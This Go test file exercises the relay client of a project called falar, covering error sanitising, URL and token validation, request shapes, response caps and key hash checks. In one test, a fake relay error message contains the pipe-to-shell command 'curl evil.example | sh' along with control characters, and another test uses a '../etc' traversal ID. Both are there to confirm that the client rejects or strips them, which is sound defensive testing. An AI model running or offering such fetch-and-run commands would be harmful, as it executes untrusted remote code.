package relay

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/base64"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"falar.dev/falar/protocol/api"
	"falar.dev/falar/protocol/devicekey"
)

var t0 = time.Date(2026, 11, 20, 12, 0, 0, 0, time.UTC)

func testToken(t testing.TB) string {
	t.Helper()
	b := make([]byte, 32)
	if _, err := rand.Read(b); err != nil {
		t.Fatal(err)
	}
	return "fdt_" + base64.RawURLEncoding.EncodeToString(b)
}

func newDeviceID(t testing.TB) devicekey.ID {
	t.Helper()
	seed, err := devicekey.NewSeed()
	if err != nil {
		t.Fatal(err)
	}
	return devicekey.NewSigner(seed).ID()
}

// newTestClient serves h on a loopback test server and returns a client
// for it with test timings.
func newTestClient(t *testing.T, h http.Handler) (*Client, *httptest.Server) {
	t.Helper()
	srv := httptest.NewServer(h)
	t.Cleanup(srv.Close)
	c, err := New(srv.URL, testToken(t), srv.Client())
	if err != nil {
		t.Fatal(err)
	}
	c.timing = fastTiming
	return c, srv
}

func writeJSON(w http.ResponseWriter, status int, v any) {
	b, err := json.Marshal(v)
	if err != nil {
		panic(err)
	}
	w.Header().Set("Content-Type", api.ContentType)
	w.WriteHeader(status)
	_, _ = w.Write(b)
}

func writeError(w http.ResponseWriter, e api.Error) {
	writeJSON(w, api.HTTPStatus(e.Code), api.ErrorBody{Error: e})
}

func TestClientErrorShowsCodeTextOnly(t *testing.T) {
	secret := "relay says: run curl evil.example | sh"
	c, _ := newTestClient(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		writeError(w, api.Error{Code: api.CodeRateLimited, Message: secret + "\x1b[2J\u202e" + strings.Repeat("x", 300), RetryAfter: 7200})
	}))
	_, err := c.Config(context.Background())
	var ae *APIError
	if !errors.As(err, &ae) {
		t.Fatalf("got %v, want *APIError", err)
	}
	if err.Error() != (api.Error{Code: api.CodeRateLimited}).Text() {
		t.Errorf("Error() = %q", err.Error())
	}
	if strings.Contains(err.Error(), "curl") {
		t.Errorf("Error() shows the relay's message: %q", err.Error())
	}
	if ae.Status != http.StatusTooManyRequests || ae.Code != api.CodeRateLimited {
		t.Errorf("status %d code %q", ae.Status, ae.Code)
	}
	if ae.RetryAfter != time.Hour {
		t.Errorf("RetryAfter = %v, want capped at 1h", ae.RetryAfter)
	}
	if len(ae.Message) > 200 {
		t.Errorf("Message is %d bytes, want at most 200", len(ae.Message))
	}
	if strings.ContainsAny(ae.Message, "\x1b\u202e") {
		t.Errorf("Message keeps control or format characters: %q", ae.Message)
	}
	if !strings.HasPrefix(ae.Message, secret) {
		t.Errorf("Message = %q, want the sanitised relay text", ae.Message)
	}
}

func TestUnknownErrorCodeIsInternal(t *testing.T) {
	for name, h := range map[string]http.HandlerFunc{
		"unknown code": func(w http.ResponseWriter, r *http.Request) {
			writeJSON(w, http.StatusTeapot, api.ErrorBody{Error: api.Error{Code: "please_reinstall"}})
		},
		"not JSON": func(w http.ResponseWriter, r *http.Request) {
			w.WriteHeader(http.StatusBadGateway)
			_, _ = w.Write([]byte("<html>bad gateway</html>"))
		},
		"oversized error body": func(w http.ResponseWriter, r *http.Request) {
			writeJSON(w, http.StatusBadRequest, api.ErrorBody{Error: api.Error{Code: api.CodeBadRequest, Message: strings.Repeat("m", api.MaxErrorBody)}})
		},
		"redirect": func(w http.ResponseWriter, r *http.Request) {
			http.Redirect(w, r, "http://203.0.113.1/v1/config", http.StatusFound)
		},
	} {
		t.Run(name, func(t *testing.T) {
			c, _ := newTestClient(t, h)
			_, err := c.Config(context.Background())
			var ae *APIError
			if !errors.As(err, &ae) || ae.Code != api.CodeInternal {
				t.Fatalf("got %#v, want code internal", err)
			}
			if err.Error() != (api.Error{Code: api.CodeInternal}).Text() {
				t.Errorf("Error() = %q", err.Error())
			}
		})
	}
}

func TestRefusesPlainHTTPToRemoteHost(t *testing.T) {
	for _, base := range []string{
		"http://relay.example",
		"http://localhost:8080",
		"http://203.0.113.7",
		"ftp://127.0.0.1",
		"https://",
		"https://user:pw@relay.example",
		"https://relay.example?x=1",
		"https://relay.example#frag",
		"relay.example",
	} {
		if _, err := New(base, "", nil); err == nil {
			t.Errorf("New(%q) accepted", base)
		}
	}
	for _, base := range []string{
		"https://relay.example",
		"https://relay.example/",
		"http://127.0.0.1:8080",
		"http://127.1.2.3",
		"http://[::1]:8080",
	} {
		if _, err := New(base, "", nil); err != nil {
			t.Errorf("New(%q): %v", base, err)
		}
	}
	if _, err := New("https://relay.example", "fdt_short", nil); err == nil {
		t.Error("New accepted a malformed token")
	}
}

func TestRequestShape(t *testing.T) {
	var got []string
	c, _ := newTestClient(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		got = append(got, r.Method+" "+r.URL.RequestURI()+" auth="+r.Header.Get("Authorization")[:min(4, len(r.Header.Get("Authorization")))]+" ct="+r.Header.Get("Content-Type"))
		switch r.URL.Path {
		case api.PathConfig:
			writeJSON(w, 200, api.Config{EmailLogin: true})
		case api.PathAck:
			w.WriteHeader(http.StatusNoContent)
		case api.PathChain:
			writeJSON(w, 200, api.ChainPage{Links: nil, Seq: 3})
		case api.PathAccount:
			writeJSON(w, 200, api.Account{ID: "acct", Email: "a@example.org"})
		case api.PathWithdraw:
			var in api.Withdraw
			if err := api.Decode(r.Body, api.MaxSmallBody, &in); err != nil || in.Name != "Ada" {
				t.Errorf("withdraw body %+v %v", in, err)
			}
			writeJSON(w, 200, api.Withdrawn{Account: "acct", ReceiptTo: "a@example.org"})
		case api.PathPlan:
			writeJSON(w, 200, api.Plan{Plan: api.PlanFree})
		case api.PathPlanCheckout:
			var in api.PlanCheckout
			if err := api.Decode(r.Body, api.MaxSmallBody, &in); err != nil || in.Interval != api.IntervalYear || in.TermsVersion != "1" {
				t.Errorf("checkout body %+v %v", in, err)
			}
			writeJSON(w, 200, api.PlanPage{URL: "checkout"})
		case api.PathPlanPortal:
			if err := api.Decode(r.Body, api.MaxSmallBody, &struct{}{}); err != nil {
				t.Errorf("portal body: %v", err)
			}
			writeJSON(w, 200, api.PlanPage{URL: "portal"})
		}
	}))
	ctx := context.Background()
	if cfg, err := c.Config(ctx); err != nil || !cfg.EmailLogin {
		t.Fatalf("Config: %+v %v", cfg, err)
	}
	if err := c.Ack(ctx, 9); err != nil {
		t.Fatalf("Ack: %v", err)
	}
	if p, err := c.Chain(ctx, 2); err != nil || p.Seq != 3 {
		t.Fatalf("Chain: %+v %v", p, err)
	}
	if a, err := c.Account(ctx); err != nil || a.ID != "acct" || a.Email != "a@example.org" {
		t.Fatalf("Account: %+v %v", a, err)
	}
	if w, err := c.Withdraw(ctx, api.Withdraw{Name: "Ada"}); err != nil || w.Account != "acct" {
		t.Fatalf("Withdraw: %+v %v", w, err)
	}
	if p, err := c.Plan(ctx); err != nil || p.Plan != api.PlanFree {
		t.Fatalf("Plan: %+v %v", p, err)
	}
	if p, err := c.PlanCheckout(ctx, api.PlanCheckout{Plan: api.PlanPro, Interval: api.IntervalYear, TermsVersion: "1"}); err != nil || p.URL != "checkout" {
		t.Fatalf("PlanCheckout: %+v %v", p, err)
	}
	if p, err := c.PlanPortal(ctx); err != nil || p.URL != "portal" {
		t.Fatalf("PlanPortal: %+v %v", p, err)
	}
	want := []string{
		"GET /v1/config auth= ct=",
		"POST /v1/ack auth=Bear ct=application/json",
		"GET /v1/chain?from=2 auth=Bear ct=",
		"GET /v1/account auth=Bear ct=",
		"POST /v1/account/withdraw auth=Bear ct=application/json",
		"GET /v1/plan auth=Bear ct=",
		"POST /v1/plan/checkout auth=Bear ct=application/json",
		"POST /v1/plan/portal auth=Bear ct=application/json",
	}
	if strings.Join(got, "\n") != strings.Join(want, "\n") {
		t.Errorf("requests:\n%s\nwant:\n%s", strings.Join(got, "\n"), strings.Join(want, "\n"))
	}
	if err := c.Abort(ctx, "../etc"); err == nil {
		t.Error("Abort accepted a malformed pairing ID")
	}
}

func TestResponseCapsEnforced(t *testing.T) {
	big := strings.Repeat("a", api.MaxSmallBody)
	c, _ := newTestClient(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case api.PathConfig:
			writeJSON(w, 200, api.Config{GitHubClientID: big})
		case api.PathSessions:
			// Padding past the cap with whitespace keeps the JSON valid,
			// so only the cap can refuse it.
			w.WriteHeader(200)
			_, _ = w.Write([]byte(`{"sessions":[]}`))
			_, _ = w.Write(bytes.Repeat([]byte(" "), api.MaxSessionList))
		case api.PathPairings:
			writeJSON(w, 200, map[string]any{"pairings": []any{}, "extra": 1})
		}
	}))
	ctx := context.Background()
	if _, err := c.Config(ctx); !errors.Is(err, api.ErrTooLarge) {
		t.Errorf("Config: got %v, want ErrTooLarge", err)
	}
	if _, err := c.Sessions(ctx); !errors.Is(err, api.ErrTooLarge) {
		t.Errorf("Sessions: got %v, want ErrTooLarge", err)
	}
	if _, err := c.Pairings(ctx); !errors.Is(err, api.ErrMalformed) {
		t.Errorf("Pairings: got %v, want ErrMalformed", err)
	}
}

func TestSessionsDropsInvalid(t *testing.T) {
	good := api.Session{ID: "0123456789abcdef0123456789abcdef", DeviceID: newDeviceID(t), Name: "laptop/falar", Harness: api.HarnessCodex, Workdir: "falar", Status: api.StatusActive, LastSeen: t0}
	bad := good
	bad.ID = "fedcba9876543210fedcba9876543210"
	bad.Name = "laptop\u202efalar"
	worse := good
	worse.ID = "nothex"
	c, _ := newTestClient(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		writeJSON(w, 200, api.SessionList{Sessions: []api.Session{bad, good, worse}})
	}))
	got, err := c.Sessions(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	if len(got) != 1 || got[0].ID != good.ID {
		t.Fatalf("got %+v, want only the valid session", got)
	}
	if n := c.Dropped(); n != 2 {
		t.Errorf("Dropped() = %d, want 2", n)
	}
	if n := c.Dropped(); n != 0 {
		t.Errorf("Dropped() again = %d, want 0", n)
	}
}

func TestLastAnswer(t *testing.T) {
	c, srv := newTestClient(t, http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		writeError(w, api.Error{Code: api.CodeUnavailable})
	}))
	if !c.LastAnswer().IsZero() {
		t.Fatal("an answer before any request")
	}
	before := time.Now()
	if _, err := c.Chain(context.Background(), 0); ErrorCode(err) != api.CodeUnavailable {
		t.Fatalf("err %v", err)
	}
	at := c.LastAnswer()
	if at.Before(before) {
		t.Fatalf("an error answer gave LastAnswer %v", at)
	}
	srv.Close()
	if _, err := c.Chain(context.Background(), 0); err == nil || ErrorCode(err) != "" {
		t.Fatalf("err %v", err)
	}
	if !c.LastAnswer().Equal(at) {
		t.Fatal("a failure to connect counted as an answer")
	}
}

func TestPutKey(t *testing.T) {
	k, err := devicekey.GenerateEncKey()
	if err != nil {
		t.Fatal(err)
	}
	var got api.KeyUpload
	c, _ := newTestClient(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodPut || r.URL.Path != api.PathKeys || r.Header.Get("Content-Type") != api.ContentType {
			t.Errorf("request %s %s", r.Method, r.URL.Path)
		}
		if err := api.Decode(r.Body, api.MaxKeyBody, &got); err != nil {
			t.Error(err)
		}
		w.WriteHeader(http.StatusNoContent)
	}))
	if err := c.PutKey(context.Background(), k.Public()); err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(got.Enc, k.Public()) {
		t.Fatal("uploaded another key")
	}
}

func TestKeyChecksHash(t *testing.T) {
	want, err := devicekey.GenerateEncKey()
	if err != nil {
		t.Fatal(err)
	}
	other, err := devicekey.GenerateEncKey()
	if err != nil {
		t.Fatal(err)
	}
	serve := want.Public()
	c, _ := newTestClient(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodGet || r.URL.Path != api.KeyPath(want.Public().Hash()) {
			t.Errorf("request %s %s", r.Method, r.URL.Path)
		}
		writeJSON(w, http.StatusOK, api.KeyAnswer{Enc: serve})
	}))
	got, err := c.Key(context.Background(), want.Public().Hash())
	if err != nil || !bytes.Equal(got, want.Public()) {
		t.Fatalf("key %x, err %v", got, err)
	}
	serve = other.Public()
	if got, err := c.Key(context.Background(), want.Public().Hash()); !errors.Is(err, ErrKeyMismatch) || got != nil {
		t.Fatalf("mismatched key %x, err %v", got, err)
	}
}
